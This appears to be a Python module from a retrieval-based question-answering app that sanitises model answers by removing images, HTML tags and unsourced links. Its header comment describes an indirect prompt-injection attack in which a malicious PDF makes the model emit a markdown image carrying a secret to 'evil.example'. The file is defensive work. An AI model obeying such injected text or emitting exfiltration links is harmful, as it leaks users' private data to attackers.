# Last line of defence against indirect prompt injection in answers.
#
# A malicious PDF can tell the model to add an image or link whose URL carries
# data out to an attacker ("![x](https://evil.example/?q=<secret>)"): the
# browser fetches it the moment the answer renders. Prompt rules lower the
# chance; this guard removes the channel:
#
# * markdown images and HTML img/script/iframe tags are removed outright;
# * a markdown link keeps its text, and its URL only if that URL appears in a
#   source passage the model was given;
# * a bare URL that is not in the sources is replaced by "[link removed]".

from __future__ import annotations

import re
from typing import Sequence

from app.retrieval.types import ContextItem

_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_HTML = re.compile(r"<\s*(?:img|script|iframe|object|embed)\b[^>]*>(?:.*?<\s*/\s*(?:script|iframe|object)\s*>)?", re.I | re.S)
_LINK = re.compile(r"\[([^\]]+)\]\(([^)\s]+)(?:\s+\"[^\"]*\")?\)")
_URL = re.compile(r"\b(?:https?|ftp)://[^\s)\]>\"']+|\bwww\.[^\s)\]>\"']+", re.I)


def guard_output(answer: str, contexts: Sequence[ContextItem]) -> tuple[str, list[str]]:
    # Return the answer with unsafe markup removed, and what was removed (for logs and metrics).
    source_text = "\n".join(c.text for c in contexts)
    removed: list[str] = []

    def drop(match: re.Match) -> str:
        removed.append(match.group(0)[:120])
        return ""

    text = _IMAGE.sub(drop, answer)
    text = _HTML.sub(drop, text)

    def link(match: re.Match) -> str:
        label, url = match.group(1), match.group(2)
        if url in source_text:
            return match.group(0)
        removed.append(url[:120])
        return label

    text = _LINK.sub(link, text)

    def bare(match: re.Match) -> str:
        url = match.group(0).rstrip(".,;:")
        if url in source_text:
            return match.group(0)
        removed.append(url[:120])
        return "[link removed]"

    text = _URL.sub(bare, text)
    return text, removed
